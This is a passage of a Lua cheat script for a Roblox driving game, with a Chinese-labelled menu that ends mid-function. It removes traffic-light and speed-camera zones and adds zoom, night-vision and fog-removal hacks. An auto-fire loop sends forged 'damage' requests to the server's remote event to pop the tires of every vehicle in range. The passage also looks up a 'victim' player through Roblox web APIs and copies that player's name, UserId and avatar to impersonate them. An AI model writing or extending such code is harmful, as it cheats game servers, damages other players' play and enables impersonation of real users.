            local world               = ws:FindFirstChild("World")
            local interactive         = world and world:FindFirstChild("Interactive")
            local intersectionsFolder = interactive and interactive:FindFirstChild("Intersections")
            if not intersectionsFolder then return end
            if state then
                for _, obj in ipairs(intersectionsFolder:GetDescendants()) do
                    if obj.Name == "_TrafficLightArea" then
                        obj:Destroy()
                    end
                end
                trafficLightConnection = intersectionsFolder.DescendantAdded:Connect(function(descendant)
                    if descendant.Name == "_TrafficLightArea" then
                        task.defer(function()
                            if descendant and descendant.Parent then
                                descendant:Destroy()
                            end
                        end)
                    end
                end)
            else
                if trafficLightConnection then
                    trafficLightConnection:Disconnect()
                    trafficLightConnection = nil
                end
            end
    end} end)
end)

run(function()
    local speedCameraEnabled    = false
    local speedCameraConnection = nil
    safe("w",function() return sec_T18:AddToggle{"防测速仪",speedCameraEnabled,function(state)
            speedCameraEnabled = state
            local world       = ws:FindFirstChild("World")
            local interactive = world and world:FindFirstChild("Interactive")
            if not interactive then return end
            if state then
                for _, obj in ipairs(interactive:GetDescendants()) do
                    if obj.Name == "_SpeedCameraArea" then
                        obj:Destroy()
                    end
                end
                speedCameraConnection = interactive.DescendantAdded:Connect(function(descendant)
                    if descendant.Name == "_SpeedCameraArea" then
                        task.defer(function()
                            if descendant and descendant.Parent then
                                descendant:Destroy()
                            end
                        end)
                    end
                end)
            else
                if speedCameraConnection then
                    speedCameraConnection:Disconnect()
                    speedCameraConnection = nil
                end
            end
    end} end)
end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
end
do
    local tab_T19 = safe("tab",function() return Window:AddTab{"视觉","grid"} end)
    local sec_T19 = tab_T19 and safe("sec",function() return tab_T19:AddSection("视觉") end)
    local about = sec_T19 or ({})
run = function(func) func() end
run(function()
    _G.Camera = {
        ZoomEnabled = false,
        FOVEnabled = false,
        ZoomDistance = 128,
        FieldOfView = 70,
        Connection = nil
    }

    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local Workspace   = game:GetService("Workspace")
    local LocalPlayer = Players.LocalPlayer

    local function applyCameraSettings()
        if not LocalPlayer then return end
        if _G.Camera.ZoomEnabled then
            LocalPlayer.CameraMaxZoomDistance = _G.Camera.ZoomDistance
        end

        if _G.Camera.FOVEnabled and Workspace.CurrentCamera then
            Workspace.CurrentCamera.FieldOfView = _G.Camera.FieldOfView
        end
    end

    local function resetCameraSettings()
        if LocalPlayer then
            LocalPlayer.CameraMaxZoomDistance = 128
        end

        if Workspace.CurrentCamera then
            Workspace.CurrentCamera.FieldOfView = 70
        end
    end

    local function startLoop()
        if _G.Camera.Connection then
            _G.Camera.Connection:Disconnect()
        end
        _G.Camera.Connection = RunService.Heartbeat:Connect(function()
            applyCameraSettings()
        end)
    end

    local function stopLoop()
        if _G.Camera.Connection then
            _G.Camera.Connection:Disconnect()
            _G.Camera.Connection = nil
        end
        resetCameraSettings()
    end

    Workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
        if _G.Camera.FOVEnabled and Workspace.CurrentCamera then
            Workspace.CurrentCamera.FieldOfView = _G.Camera.FieldOfView
        end
    end)

    _G.CameraFunctions = {
        apply = applyCameraSettings,
        reset = resetCameraSettings,
        start = startLoop,
        stop = stopLoop
    }
end)

run(function()
    safe("w",function() return sec_T19:AddToggle{"开启/关闭缩放距离",false,function(Value)
            _G.Camera.ZoomEnabled = Value
            if _G.Camera.ZoomEnabled or _G.Camera.FOVEnabled then
                _G.CameraFunctions.start()
            else
                _G.CameraFunctions.stop()
            end
        end} end)
    safe("w",function() return sec_T19:AddSlider{"设置缩放距离",128,200000,128,function(Value)
            _G.Camera.ZoomDistance = Value
            if _G.Camera.ZoomEnabled then
                game:GetService("Players").LocalPlayer.CameraMaxZoomDistance = Value
            end
        end} end)
about:AddSeparator()
    safe("w",function() return sec_T19:AddToggle{"开启/关闭焦距",false,function(Value)
            _G.Camera.FOVEnabled = Value
            if _G.Camera.ZoomEnabled or _G.Camera.FOVEnabled then
                _G.CameraFunctions.start()
            else
                _G.CameraFunctions.stop()
            end
        end} end)
    safe("w",function() return sec_T19:AddSlider{"设置焦距",0.1,120,70,function(Value)
            _G.Camera.FieldOfView = Value
            if _G.Camera.FOVEnabled and game.Workspace.CurrentCamera then
                game.Workspace.CurrentCamera.FieldOfView = Value
            end
        end} end)
end)

about:AddSeparator()
local run = function(func) func() end

run(function()
    local Lighting = game:GetService("Lighting")
    local RunService = game:GetService("RunService")

    local NightVision = {
        Active = false,
        Brightness = 1,
        UpdateInterval = 0.2,
        OriginalSettings = {
            Ambient = Lighting.Ambient,
            OutdoorAmbient = Lighting.OutdoorAmbient,
            Brightness = Lighting.Brightness,
            ClockTime = Lighting.ClockTime
        },
        Connection = nil
    }

    safe("w",function() return sec_T19:AddSlider{"设置夜视亮度",1,30,1,function(Value)
            NightVision.Brightness = Value
            if NightVision.Active then
                Lighting.Brightness = Value
            end
        end} end)

    safe("w",function() return sec_T19:AddToggle{"开启/关闭夜视",false,function(Enabled)
            if NightVision.Connection then
                NightVision.Connection:Disconnect()
                NightVision.Connection = nil
            end
            NightVision.Active = Enabled
            if Enabled then
                Lighting.Ambient = Color3.new(1, 1, 1)
                Lighting.OutdoorAmbient = Color3.new(1, 1, 1)
                Lighting.Brightness = NightVision.Brightness
                Lighting.ClockTime = 12
                NightVision.Connection = RunService.Heartbeat:Connect(function()
                    Lighting.Ambient = Color3.new(1, 1, 1)
                    Lighting.OutdoorAmbient = Color3.new(1, 1, 1)
                    Lighting.Brightness = NightVision.Brightness
                end)
            else
                for setting, value in pairs(NightVision.OriginalSettings) do
                    Lighting[setting] = value
                end
            end
    end} end)
end)
local run = function(func) func() end

run(function()
    local Lighting = game:GetService("Lighting")
    local RunService = game:GetService("RunService")

    local FogController = {
        _originalFogEnd = Lighting.FogEnd,
        _originalAtmospheres = {},
        _active = false,
        _connection = nil
    }

    for _, obj in pairs(Lighting:GetDescendants()) do
        if obj:IsA("Atmosphere") then
            table.insert(FogController._originalAtmospheres, obj:Clone())
        end
    end

    local function UpdateFog(state)
        if state then
            Lighting.FogEnd = 100000
            for _, obj in pairs(Lighting:GetDescendants()) do
                if obj:IsA("Atmosphere") then
                    obj:Destroy()
                end
            end
        else
            Lighting.FogEnd = FogController._originalFogEnd
            for _, atmosphere in pairs(FogController._originalAtmospheres) do
                atmosphere:Clone().Parent = Lighting
            end
        end
    end

    local function SetActive(state)
        FogController._active = state
        if FogController._connection then
            FogController._connection:Disconnect()
            FogController._connection = nil
        end
        UpdateFog(state)
        if state then
            FogController._connection = RunService.Heartbeat:Connect(function()
                if Lighting.FogEnd ~= 100000 then
                    Lighting.FogEnd = 100000
                end
                for _, obj in pairs(Lighting:GetDescendants()) do
                    if obj:IsA("Atmosphere") then
                        obj:Destroy()
                    end
                end
            end)
        end
    end

    safe("w",function() return sec_T19:AddToggle{"除雾",false,function(Value)
            SetActive(Value)
        end} end)
end)
safe("w",function() return sec_T19:AddToggle{"无阴影",false,function(Value)
        Lighting.GlobalShadows = not Value
    end} end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)

end
do
  local tab_T20 = safe("tab",function() return Window:AddTab{"破胎","grid"} end)
  local sec_T20 = tab_T20 and safe("sec",function() return tab_T20:AddSection("破胎") end)
  local pt = sec_T20 or ({})

    safe("w",function() return   end)

run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer
    local ReplicatedStorage = game:GetService("ReplicatedStorage")

    local Event = ReplicatedStorage:WaitForChild("Remote"):WaitForChild("PlayerEvent")

    local autoPopEnabled = false
    local tireRange = 200
    local popInterval = 0.05
    local popCoroutine = nil

    local function collectWheelCollisions(instance, out)
        for _, child in ipairs(instance:GetChildren()) do
            if child:IsA("BasePart") and child.Name == "WheelCollision" then
                table.insert(out, child)
            else
                collectWheelCollisions(child, out)
            end
        end
    end

    local function getTires()
        local tires = {}
        local gameplay = workspace:FindFirstChild("Gameplay")
        if not gameplay then return tires end
        local vehicles = gameplay:FindFirstChild("Vehicles")
        if not vehicles then return tires end

        for _, vehicle in ipairs(vehicles:GetChildren()) do
            if vehicle:IsA("Model") then
                collectWheelCollisions(vehicle, tires)
            end
        end
        return tires
    end

    local function getOrigin()
        local cam = workspace.CurrentCamera
        if cam then return cam.CFrame.Position end
        local char = LocalPlayer.Character
        local hrp = char and char:FindFirstChild("HumanoidRootPart")
        return hrp and hrp.Position or Vector3.new(0, 0, 0)
    end

    local function popTire(tirePart)
        if not tirePart or not tirePart.Parent then return end
        local origin = getOrigin()
        local direction = (tirePart.Position - origin).Unit
        pcall(function()
            Event:FireServer("damage", {
                targetTire = tirePart,
                shotCode = {
                    origin,
                    direction
                },
                pos = tirePart.Position
            })
        end)
    end

    local function startPopLoop()
        if popCoroutine then
            task.cancel(popCoroutine)
            popCoroutine = nil
        end

        popCoroutine = task.spawn(function()
            while autoPopEnabled do
                local char = LocalPlayer.Character
                local hrp = char and char:FindFirstChild("HumanoidRootPart")
                if hrp then
                    local myPos = hrp.Position
                    for _, tirePart in ipairs(getTires()) do
                        if tirePart and tirePart.Parent then
                            local dist = (myPos - tirePart.Position).Magnitude
                            if dist <= tireRange then
                                popTire(tirePart)
                            end
                        end
                    end
                end
                task.wait(popInterval)
            end
        end)
    end

    safe("w",function() return sec_T20:AddToggle{"自动打爆车胎",false,function(Value)
            autoPopEnabled = Value
            if Value then
                startPopLoop()
            else
                if popCoroutine then
                    task.cancel(popCoroutine)
                    popCoroutine = nil
                end
            end
        end} end)

    safe("w",function() return sec_T20:AddSlider{"打胎范围",10,9999,200,function(Value)
            tireRange = Value
        end} end)
end)

end
do
  local tab_T21 = safe("tab",function() return Window:AddTab{"娱乐","grid"} end)
  local sec_T21 = tab_T21 and safe("sec",function() return tab_T21:AddSection("娱乐") end)
  local yl = sec_T21 or ({})

local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer

    local currentAnimId = nil
    local animEnabled = false
    local originalAnimateScript = nil

    local DefaultAnimations = {
        idle1 = "180435571",
        idle2 = "180435571",
        walk = "180426354",
        run = "180435874",
        jump = "180426354",
        climb = "180426354",
        fall = "180426354"
    }

    local AnimationPacks = {
        vampire = { name = "吸血鬼", idle1 = "1083445855", idle2 = "1083450166", walk = "1083473930", run = "1083462077", jump = "1083455352", climb = "1083439238", fall = "1083443587" },
        hero = { name = "英雄", idle1 = "616111295", idle2 = "616113536", walk = "616122287", run = "616117076", jump = "616115533", climb = "616104706", fall = "616108001" },
        zombie = { name = "经典僵尸", idle1 = "616158929", idle2 = "616160636", walk = "616168032", run = "616163682", jump = "616161997", climb = "616156119", fall = "616157476" },
        mage = { name = "法师", idle1 = "707742142", idle2 = "707855907", walk = "707897309", run = "707861613", jump = "707853694", climb = "707826056", fall = "707829716" },
        ghost = { name = "幽灵", idle1 = "616006778", idle2 = "616008087", walk = "616010382", run = "616013216", jump = "616008936", climb = "616003713", fall = "616005863" },
        elder = { name = "长者", idle1 = "845397899", idle2 = "845400520", walk = "845403856", run = "845386501", jump = "845398858", climb = "845392038", fall = "845396048" },
        float = { name = "悬浮", idle1 = "616006778", idle2 = "616008087", walk = "616013216", run = "616010382", jump = "616008936", climb = "616003713", fall = "616005863" },
        astronaut = { name = "宇航员", idle1 = "891621366", idle2 = "891633237", walk = "891667138", run = "891636393", jump = "891627522", climb = "891609353", fall = "891617961" },
        ninja = { name = "忍者", idle1 = "656117400", idle2 = "656118341", walk = "656121766", run = "656118852", jump = "656117878", climb = "656114359", fall = "656115606" },
        werewolf = { name = "狼人", idle1 = "1083195517", idle2 = "1083214717", walk = "1083178339", run = "1083216690", jump = "1083218792", climb = "1083182000", fall = "1083189019" },
        cartoon = { name = "卡通", idle1 = "742637544", idle2 = "742638445", walk = "742640026", run = "742638842", jump = "742637942", climb = "742636889", fall = "742637151" },
        pirate = { name = "海盗", idle1 = "750781874", idle2 = "750782770", walk = "750785693", run = "750783738", jump = "750782230", climb = "750779899", fall = "750780242" },
        stealth = { name = "潜行", idle1 = "1132473842", idle2 = "1132477671", walk = "1132510133", run = "1132494274", jump = "1132489853", climb = "1132461372", fall = "1132469004" },
        toy = { name = "玩具", idle1 = "782841498", idle2 = "782845736", walk = "782843345", run = "782842708", jump = "782847020", climb = "782843869", fall = "782846423" },
        knight = { name = "骑士", idle1 = "657595757", idle2 = "657568135", walk = "657552124", run = "657564596", jump = "658409194", climb = "658360781", fall = "657600338" },
        confident = { name = "自信", idle1 = "1069977950", idle2 = "1069987858", walk = "1070017263", run = "1070001516", jump = "1069984524", climb = "1069946257", fall = "1069973677" },
        popstar = { name = "流行明星", idle1 = "1212900985", idle2 = "1212900985", walk = "1212980338", run = "1212980348", jump = "1212954642", climb = "1213044953", fall = "1212900995" },
        princess = { name = "公主", idle1 = "941003647", idle2 = "941013098", walk = "941028902", run = "941015281", jump = "941008832", climb = "940996062", fall = "941000007" },
        cowboy = { name = "牛仔", idle1 = "1014390418", idle2 = "1014398616", walk = "1014421541", run = "1014401683", jump = "1014394726", climb = "1014380606", fall = "1014384571" },
        patrol = { name = "巡逻", idle1 = "1149612882", idle2 = "1150842221", walk = "1151231493", run = "1150967949", jump = "1150944216", climb = "1148811837", fall = "1148863382" }
    }

    local function saveOriginalAnimation()
        local char = LocalPlayer.Character
        if not char then return end
        local oldAnim = char:FindFirstChild("Animate")
        if oldAnim and not originalAnimateScript then
            originalAnimateScript = oldAnim:Clone()
        end
    end

    local function setAnimation(animData)
        local player = game.Players.LocalPlayer
        if not player or not player.Character then return false end

        local animate = player.Character:FindFirstChild("Animate")
        if not animate then return false end

        saveOriginalAnimation()

        animate.Disabled = true
        task.wait(0.1)

        if animate.idle and animate.idle.Animation1 then
            animate.idle.Animation1.AnimationId = "rbxassetid://" .. animData.idle1
        end
        if animate.idle and animate.idle.Animation2 then
            animate.idle.Animation2.AnimationId = "rbxassetid://" .. animData.idle2
        end
        if animate.walk and animate.walk.WalkAnim then
            animate.walk.WalkAnim.AnimationId = "rbxassetid://" .. animData.walk
        end
        if animate.run and animate.run.RunAnim then
            animate.run.RunAnim.AnimationId = "rbxassetid://" .. animData.run
        end
        if animate.jump and animate.jump.JumpAnim then
            animate.jump.JumpAnim.AnimationId = "rbxassetid://" .. animData.jump
        end
        if animate.climb and animate.climb.ClimbAnim then
            animate.climb.ClimbAnim.AnimationId = "rbxassetid://" .. animData.climb
        end
        if animate.fall and animate.fall.FallAnim then
            animate.fall.FallAnim.AnimationId = "rbxassetid://" .. animData.fall
        end

        animate.Disabled = false
        return true
    end

    local function resetToDefault()
        local player = game.Players.LocalPlayer
        if not player or not player.Character then return end

        if originalAnimateScript then
            local currentAnimate = player.Character:FindFirstChild("Animate")
            if currentAnimate then
                currentAnimate:Destroy()
            end
            local restoredAnimate = originalAnimateScript:Clone()
            restoredAnimate.Parent = player.Character
        else
            local animate = player.Character:FindFirstChild("Animate")
            if not animate then return end

            animate.Disabled = true
            task.wait(0.1)

            local function setId(obj, id)
                if obj and id then obj.AnimationId = "http://www.roblox.com/asset/?id=" .. tostring(id) end
            end

            if animate.idle then
                setId(animate.idle:FindFirstChild("Animation1"), DefaultAnimations.idle1)
                setId(animate.idle:FindFirstChild("Animation2"), DefaultAnimations.idle2)
            end
            if animate.walk then setId(animate.walk:FindFirstChild("WalkAnim"), DefaultAnimations.walk) end
            if animate.run then setId(animate.run:FindFirstChild("RunAnim"), DefaultAnimations.run) end
            if animate.jump then setId(animate.jump:FindFirstChild("JumpAnim"), DefaultAnimations.jump) end
            if animate.climb then setId(animate.climb:FindFirstChild("ClimbAnim"), DefaultAnimations.climb) end
            if animate.fall then setId(animate.fall:FindFirstChild("FallAnim"), DefaultAnimations.fall) end

            animate.Disabled = false
        end
    end

    local function reapplyAnimation()
        if animEnabled and currentAnimId then
            task.wait(0.5)
            setAnimation(currentAnimId)
        end
    end

    if LocalPlayer.Character then
        saveOriginalAnimation()
    end

    LocalPlayer.CharacterAdded:Connect(function()
        originalAnimateScript = nil
        task.wait(0.5)
        saveOriginalAnimation()
        reapplyAnimation()
    end)

    local packNames = {}
    for _, pack in pairs(AnimationPacks) do
        table.insert(packNames, pack.name)
    end

    safe("w",function() return sec_T21:AddDropdown{Name="选择动画包",Options=packNames,Default="",Multi=false,Callback=function(selected)
            for _, pack in pairs(AnimationPacks) do
                if pack.name == selected then
                    currentAnimId = pack
                    if animEnabled then
                        setAnimation(pack)
                    end
                    break
                end
            end
    end} end)

    safe("w",function() return sec_T21:AddToggle{"开启/关闭动画包",false,function(Value)
            animEnabled = Value
            if Value then
                if currentAnimId then
                    setAnimation(currentAnimId)
                else
                    for _, pack in pairs(AnimationPacks) do
                        setAnimation(pack)
                        currentAnimId = pack
                        break
                    end
                end
            else
                resetToDefault()
            end
    end} end)
end)

    safe("w",function() return   end)

local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local HttpService = game:GetService("HttpService")
    local RunService = game:GetService("RunService")
    local Workspace = game:GetService("Workspace")
    local LocalPlayer = Players.LocalPlayer

    local _origName = LocalPlayer.Name
    local _origDisplayName = LocalPlayer.DisplayName
    local _origUserId = LocalPlayer.UserId
    local _spoofTarget = nil

    local function resolveUserId(victim)
        local v = tostring(victim)
        if v:match("^%d+$") then return tonumber(v) end

        local ok, res = pcall(function()
            local body = HttpService:JSONEncode({
                usernames = { v },
                excludeBannedUsers = false
            })
            local raw = game:HttpPost(
                "https://users.roblox.com/v1/usernames/users",
                body,
                "application/json",
                true
            )
            return HttpService:JSONDecode(raw)
        end)

        if ok and res and res.data and res.data[1] then
            return res.data[1].id
        end

        local ok2, raw2 = pcall(function()
            return game:HttpGet(
                "https://api.roblox.com/users/get-by-username?username=" .. v,
                true
            )
        end)

        if ok2 and raw2 then
            local okJ, data = pcall(function()
                return HttpService:JSONDecode(raw2)
            end)
            if okJ and data and data.Id then
                return data.Id
            end
        end

        return nil
    end

    local function getUserInfo(userId)
        local ok, raw = pcall(function()
            return game:HttpGet(
                "https://users.roblox.com/v1/users/" .. tostring(userId),
                true
            )
        end)
        if not ok then return nil end

        local okJ, data = pcall(function()
            return HttpService:JSONDecode(raw)
        end)

        if okJ and data then return data end
        return nil
    end

    local function applyIdentityToSelf(userInfo)
        if not userInfo then return end

        LocalPlayer.Name = userInfo.name
        LocalPlayer.UserId = userInfo.id
        LocalPlayer.CharacterAppearanceId = userInfo.id
        LocalPlayer.DisplayName = userInfo.displayName

        local char = LocalPlayer.Character
        if char then
            char.Name = userInfo.name
            local hum = char:FindFirstChildOfClass("Humanoid")
            if hum then
                hum.DisplayName = userInfo.displayName
            end
        end
    end

    local function restoreIdentity()
        LocalPlayer.Name = _origName
        LocalPlayer.UserId = _origUserId
        LocalPlayer.CharacterAppearanceId = _origUserId
        LocalPlayer.DisplayName = _origDisplayName

        local char = LocalPlayer.Character
        if char then
            char.Name = _origName
            local hum = char:FindFirstChildOfClass("Humanoid")
            if hum then
                hum.DisplayName = _origDisplayName
            end
        end
    end

    local originalAnimIds = nil
    local animSnapshotTaken = false

    local function snapshotLocalAnimate()
        local char = LocalPlayer.Character
        if not char then return nil end
        local animate = char:FindFirstChild("Animate")
        if not animate then return nil end
        local function getId(pName, cName)
            local p = animate:FindFirstChild(pName)
            local c = p and p:FindFirstChild(cName)
            if not c then return nil end
            local id = tostring(c.AnimationId)
            if id == "" then return nil end
            return id:match("(%d+)")
        end
        return {
            idle1 = getId("idle", "Animation1"),
            idle2 = getId("idle", "Animation2"),
            walk  = getId("walk", "WalkAnim"),
            run   = getId("run", "RunAnim"),
            jump  = getId("jump", "JumpAnim"),
            climb = getId("climb", "ClimbAnim"),
            fall  = getId("fall", "FallAnim")
        }
    end

    local function restoreLocalAnimate(snapshot)
        local char = LocalPlayer.Character
        if not char or not snapshot then return end
        local animate = char:FindFirstChild("Animate")
        if not animate then return end
        local function setId(parent, child, id)
            local p = animate:FindFirstChild(parent)
            local c = p and p:FindFirstChild(child)
            if c and id then
                c.AnimationId = "rbxassetid://" .. tostring(id)
            end
        end
        setId("idle", "Animation1", snapshot.idle1)
        setId("idle", "Animation2", snapshot.idle2)
        setId("walk", "WalkAnim", snapshot.walk)
        setId("run", "RunAnim", snapshot.run)
        setId("jump", "JumpAnim", snapshot.jump)
        setId("climb", "ClimbAnim", snapshot.climb)
        setId("fall", "FallAnim", snapshot.fall)
    end

    local parseAssetId = function(val)
        if not val then return nil end
        if type(val) == "number" then return val > 0 and val or nil end
        local d = string.match(tostring(val), "%d+")
        return d and tonumber(d) or nil
    end

    local rgbForSave = function(c)
        if not c then return {r = 255, g = 255, b = 255} end
        return {r = math.floor(c.R * 255 + 0.5), g = math.floor(c.G * 255 + 0.5), b = math.floor(c.B * 255 + 0.5)}
    end

    local vectorForSave = function(v, fb)
        fb = fb or Vector3.zero
        if typeof(v) == "Vector3" then return {X = v.X, Y = v.Y, Z = v.Z} end
        if type(v) == "table" then
            return {X = tonumber(v.X or v.x) or fb.X, Y = tonumber(v.Y or v.y) or fb.Y, Z = tonumber(v.Z or v.z) or fb.Z}
        end
        return {X = fb.X, Y = fb.Y, Z = fb.Z}
    end

    local ACCESSORY_PROPS = {
        "HatAccessory", "HairAccessory", "FaceAccessory", "NeckAccessory", "ShouldersAccessory",
        "FrontAccessory", "BackAccessory", "WaistAccessory", "JacketAccessory", "ShortsAccessory",
        "SweaterAccessory", "TShirtAccessory", "PantsAccessory", "ShoesAccessory", "DressSkirtAccessory",
        "EyelashAccessory", "EyebrowAccessory", "MoodAccessory"
    }

    local getHeadShape = function(desc)
        local shape = ""
        pcall(function()
            for _, c in ipairs(desc:GetChildren()) do
                if c:IsA("BodyPartDescription") and c.BodyPart == Enum.BodyPart.Head then
                    local v = tostring(c.HeadShape or "")
                    if v ~= "" then shape = v break end
                end
            end
        end)
        return shape
    end

    local getMakeups = function(desc)
        local result, seen = {}, {}
        local function add(m)
            if not m then return end
            local aid = tonumber(m.AssetId)
            if not aid or aid <= 0 then return end
            local tn = m.MakeupType and m.MakeupType.Name or tostring(m.MakeupType or "")
            local o = tonumber(m.Order) or 1
            local k = tostring(aid) .. "|" .. tn .. "|" .. tostring(o)
            if seen[k] then return end
            seen[k] = true
            result[#result + 1] = {Order = o, AssetId = aid, MakeupType = tn}
        end
        pcall(function()
            for _, c in ipairs(desc:GetChildren()) do
                if c:IsA("MakeupDescription") then add(c) end
            end
        end)
        pcall(function()
            if #result == 0 and type(desc.GetMakeups) == "function" then
                for _, m in ipairs(desc:GetMakeups()) do add(m) end
            end
        end)
        return result
    end

    local getLayeredAccessories = function(desc)
        local result = {}
        pcall(function()
            if type(desc.GetAccessories) ~= "function" then return end
            for _, a in ipairs(desc:GetAccessories(true)) do
                if a.IsLayered then
                    result[#result + 1] = {
                        Rotation = vectorForSave(a.Rotation), AssetId = a.AssetId,
                        AccessoryType = a.AccessoryType and a.AccessoryType.Name or "Unknown",
                        Position = vectorForSave(a.Position), Order = a.Order or 1,
                        IsLayered = true, Puffiness = a.Puffiness or 0.5,
                        Scale = vectorForSave(a.Scale, Vector3.one)
                    }
                end
            end
        end)
        return result
    end

    local getRefinements = function(desc)
        local refs = {}
        pcall(function()
            if type(desc.GetAccessories) ~= "function" then return end
            for _, a in ipairs(desc:GetAccessories(true)) do
                local id = tostring(a.AssetId or 0)
                if id ~= "0" then
                    local p, s, r = a.Position, a.Scale, a.Rotation
                    local hp = p and p.Magnitude > 0.0001
                    local hs = s and (math.abs(s.X - 1) > 0.0001 or math.abs(s.Y - 1) > 0.0001 or math.abs(s.Z - 1) > 0.0001)
                    local hr = r and r.Magnitude > 0.0001
                    if hp or hs or hr then
                        local ref = refs[id] or {}
                        if hp then ref.Position = vectorForSave(p) end
                        if hs then ref.Scale = vectorForSave(s, Vector3.one) end
                        if hr then ref.Rotation = vectorForSave(r) end
                        refs[id] = ref
                    end
                end
            end
        end)
        return refs
    end

    local createCopiedProperties = function(desc)
        if not desc then return nil end
        local accLists = {}
        for _, cat in ipairs(ACCESSORY_PROPS) do accLists[cat] = {} end

        local function add(cat, id)
            if not accLists[cat] then return end
            id = tostring(id or "")
            if id ~= "" and id ~= "0" and not table.find(accLists[cat], id) then
                table.insert(accLists[cat], id)
            end
        end

        for _, cat in ipairs(ACCESSORY_PROPS) do
            pcall(function()
                for id in tostring(desc[cat] or ""):gmatch("%d+") do add(cat, id) end
            end)
        end

        pcall(function()
            if type(desc.GetAccessories) == "function" then
                local map = {
                    [Enum.AccessoryType.Hat] = "HatAccessory", [Enum.AccessoryType.Hair] = "HairAccessory",
                    [Enum.AccessoryType.Face] = "FaceAccessory", [Enum.AccessoryType.Neck] = "NeckAccessory",
                    [Enum.AccessoryType.Shoulder] = "ShouldersAccessory", [Enum.AccessoryType.Front] = "FrontAccessory",
                    [Enum.AccessoryType.Back] = "BackAccessory", [Enum.AccessoryType.Waist] = "WaistAccessory",
                    [Enum.AccessoryType.TShirt] = "TShirtAccessory", [Enum.AccessoryType.Shirt] = "ShirtAccessory",
                    [Enum.AccessoryType.Pants] = "PantsAccessory", [Enum.AccessoryType.Jacket] = "JacketAccessory",
                    [Enum.AccessoryType.Sweater] = "SweaterAccessory", [Enum.AccessoryType.Shorts] = "ShortsAccessory",
                    [Enum.AccessoryType.LeftShoe] = "ShoesAccessory", [Enum.AccessoryType.RightShoe] = "ShoesAccessory",
                    [Enum.AccessoryType.DressSkirt] = "DressSkirtAccessory", [Enum.AccessoryType.Eyebrow] = "EyebrowAccessory",
                    [Enum.AccessoryType.Eyelash] = "EyelashAccessory"
                }
                for _, a in ipairs(desc:GetAccessories(true)) do
                    if not a.IsLayered then
                        local cat = map[a.AccessoryType]
                        if cat then add(cat, a.AssetId) end
                    end
                end
            end
        end)

        local props = {
            WalkAnimation = desc.WalkAnimation or 0, MoodAnimation = desc.MoodAnimation or 0,
            ClimbAnimation = desc.ClimbAnimation or 0, FallAnimation = desc.FallAnimation or 0,
            RunAnimation = desc.RunAnimation or 0, SwimAnimation = desc.SwimAnimation or 0,
            IdleAnimation = desc.IdleAnimation or 0, JumpAnimation = desc.JumpAnimation or 0,
            Face = desc.Face or 0, Shirt = desc.Shirt or 0, Pants = desc.Pants or 0, GraphicTShirt = desc.GraphicTShirt or 0,
            RightArmColor = rgbForSave(desc.RightArmColor), TorsoColor = rgbForSave(desc.TorsoColor),
            RightLegColor = rgbForSave(desc.RightLegColor), LeftLegColor = rgbForSave(desc.LeftLegColor),
            LeftArmColor = rgbForSave(desc.LeftArmColor), HeadColor = rgbForSave(desc.HeadColor),
            Head = desc.Head or 0, Torso = desc.Torso or 0, LeftArm = desc.LeftArm or 0, RightArm = desc.RightArm or 0,
            LeftLeg = desc.LeftLeg or 0, RightLeg = desc.RightLeg or 0, HeadShape = getHeadShape(desc),
            MakeupItems = getMakeups(desc), ProportionScale = desc.ProportionScale or 0, DepthScale = desc.DepthScale or 1,
            HeightScale = desc.HeightScale or 1, WidthScale = desc.WidthScale or 1, BodyTypeScale = desc.BodyTypeScale or 0,
            HeadScale = desc.HeadScale or 1, LayeredAccessories = getLayeredAccessories(desc),
            AccessoryRefinements = getRefinements(desc), StaticFacialAnimation = false
        }

        for _, cat in ipairs(ACCESSORY_PROPS) do
            props[cat] = table.concat(accLists[cat], ",")
        end

        pcall(function() props.StaticFacialAnimation = desc.StaticFacialAnimation == true end)

        pcall(function()
            local all = {}
            for _, a in ipairs(desc:GetAccessories(true)) do
                local e = {AssetId = a.AssetId, AccessoryType = a.AccessoryType and a.AccessoryType.Name or "Unknown", IsLayered = a.IsLayered == true}
                if a.Order ~= nil then e.Order = a.Order end
                if a.Puffiness ~= nil then e.Puffiness = a.Puffiness end
                all[#all + 1] = e
            end
            props.AllAccessories = all
        end)

        pcall(function() if type(desc.GetEmotes) == "function" then props.Emotes = desc:GetEmotes() end end)
        pcall(function() if type(desc.GetEquippedEmotes) == "function" then props.EquippedEmotes = desc:GetEquippedEmotes() end end)

        return props
    end

    local applyHeadShapeToDesc = function(desc, props)
        if not desc or type(props) ~= "table" then return false end
        local shape = tostring(props.HeadShape or ""):match("^%s*(.-)%s*$")
        if shape == "" then return false end
        local headId = parseAssetId(props.Head) or parseAssetId(props.HeadAssetId)
        if not headId then return false end
        return pcall(function()
            local hd = Instance.new("BodyPartDescription")
            hd.BodyPart = Enum.BodyPart.Head
            hd.AssetId = headId
            hd.HeadShape = shape
            hd.Parent = desc
        end)
    end

    local reconstructHumanoidDescription = function(props)
        local desc = Instance.new("HumanoidDescription")
        if type(props) ~= "table" then return desc end
        local hs = tostring(props.HeadShape or ""):match("^%s*(.-)%s*$")
        local hasHS = hs ~= ""
        local hsApplied = applyHeadShapeToDesc(desc, props)

        for _, prop in ipairs({
            "Face", "Shirt", "Pants", "GraphicTShirt", "Head", "Torso",
            "LeftArm", "RightArm", "LeftLeg", "RightLeg",
            "WalkAnimation", "MoodAnimation", "ClimbAnimation", "FallAnimation",
            "RunAnimation", "SwimAnimation", "IdleAnimation", "JumpAnimation"
        }) do
            local id = parseAssetId(props[prop])
            if id and not (prop == "Head" and hasHS and hsApplied) then
                pcall(function() desc[prop] = id end)
            end
        end

        if props.StaticFacialAnimation ~= nil then
            pcall(function() desc.StaticFacialAnimation = props.StaticFacialAnimation == true end)
        end
        if type(props.Emotes) == "table" then pcall(function() desc:SetEmotes(props.Emotes) end) end
        if type(props.EquippedEmotes) == "table" then pcall(function() desc:SetEquippedEmotes(props.EquippedEmotes) end) end

        if type(props.MakeupItems) == "table" then
            for _, m in ipairs(props.MakeupItems) do
                pcall(function()
                    local aid = parseAssetId(m.AssetId)
